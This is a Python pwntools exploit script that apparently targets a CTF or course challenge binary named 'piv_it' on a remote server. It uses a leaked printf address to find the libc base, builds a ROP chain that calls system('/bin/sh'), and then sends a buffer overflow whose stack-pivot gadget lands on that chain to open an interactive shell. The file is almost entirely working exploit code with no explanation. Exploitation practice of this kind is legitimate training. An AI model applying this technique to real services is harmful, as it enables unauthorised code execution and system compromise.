#!/usr/bin/python3
from pwn import *

context.arch = 'amd64'
host = "6447.lol"
port = 9004
local = './piv_it'

context.log_level = 'info'
elf = ELF(local, checksec=False)
context.binary = elf
# context.log_level = "DEBUG"
context(terminal=['tmux', 'split-window', '-h'])

local_libc = "/lib/x86_64-linux-gnu/libc.so.6"
remote_libc = "libc6_2.39-0ubuntu8.6_amd64.so"

if args.REMOTE:
	libc = ELF(remote_libc)
	p = remote(host, port)  
	rop = ROP(remote_libc)
	# 0x000000000008a520: add rsp, 0x2c8; pop rbx; pop r12; pop r13; pop rbp; ret; 
	PIVOT_OFFSET = 0x8a520
else:
	libc = elf.libc
	p = elf.process()
	rop = ROP(libc)
	# 0x0000000000083267: add rsp, 0x2c0; pop rbp; pop r12; pop r13; ret;
	PIVOT_OFFSET = 0x83267


p.recvuntil(b' Encountered At: ')
ext = p.recvline().strip()
print(ext)

printf_addr = int(ext, 16)
libc.address = printf_addr - libc.symbols['printf']

rop_chain = p64(libc.address + rop.find_gadget(["ret"]).address) * (0x60 // 8)
pop_rdi = libc.address + rop.find_gadget(["pop rdi", "ret"]).address
rop_chain += p64(pop_rdi)
rop_chain += p64(next(libc.search(b"/bin/sh")))
rop_chain += p64(libc.symbols["system"])
print(len(rop_chain))
p.sendlineafter(b'Manual Override Initiated\n\n$ ', rop_chain)

# p.recvuntil(b' Encountered At: ')
# ext = p.recvuntil(b'\n', drop=True).strip()
# print(ext)
# main_leak = int(ext, 16)
# base_addr = main_leak - 0x1265
# main_continue = base_addr + 0x1493
# main_buffer = base_addr + 0x1493
# print(hex(main_continue))

# calculate stack overflow offset
# p.sendline(cyclic(100))
# offset = cyclic_find('kaaa')
# print(offset)

overflow = b'a' * 0x28
# overflow += p64(libc.address + rop.find_gadget(["add rsp, 0x2c0", "pop rbp", "pop r12", "pop r13", "ret"]).address)
overflow += p64(libc.address + PIVOT_OFFSET)
p.sendlineafter(b'Safe Mode Enabled\n\n$', overflow)
p.interactive()